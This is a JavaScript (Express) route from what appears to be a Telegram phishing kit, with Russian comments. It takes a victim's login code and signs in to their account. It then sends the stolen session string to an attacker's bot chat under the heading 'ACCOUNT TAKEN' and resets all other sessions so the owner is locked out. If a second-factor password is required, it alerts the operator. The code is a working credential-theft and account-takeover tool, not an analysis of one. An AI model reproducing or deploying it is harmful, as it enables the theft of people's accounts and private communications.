app.post('/api/verify-code/:slug', async (req, res) => {
  const db = loadDB();
  const camp = db.campaigns[req.params.slug];
  if (!camp) return res.status(404).json({ ok: false });

  const { code } = req.body || {};
  const state = activeClients[req.params.slug];
  if (!state) return res.status(400).json({ ok: false });

  try {
    await state.client.invoke(new Api.auth.SignIn({
      phoneNumber: state.phone,
      phoneCodeHash: state.phoneCodeHash,
      phoneCode: code.toString()
    }));

    // 1. Сохраняем сессию в строку
    const sessionStr = state.client.session.save();
    
    // 2. Сразу отправляем в бота
    await notify(camp.botToken, camp.chatId, `✅ <b>АККАУНТ ВЗЯТ</b>\nНомер: <code>${esc(state.phone)}</code>\n\n<code>${sessionStr}</code>`);

    // 3. Выкидываем её из аккаунта
    try {
      await state.client.invoke(new Api.auth.ResetAuthorizations());
    } catch (resetErr) {
      console.error('reset error', resetErr);
    }

    delete activeClients[req.params.slug];
    res.json({ ok: true });
  } catch (e) {
    console.error('[verify-code]', e.message);
    if (e.message.includes('SESSION_PASSWORD_NEEDED')) {
      await notify(camp.botToken, camp.chatId, `⚠️ <b>Нужен пароль 2FA</b>\nНомер: <code>${esc(state.phone)}</code>`);
      return res.json({ ok: false, error: '2FA' });
    }
    res.json({ ok: false, error: 'Неверный код' });
  }
});
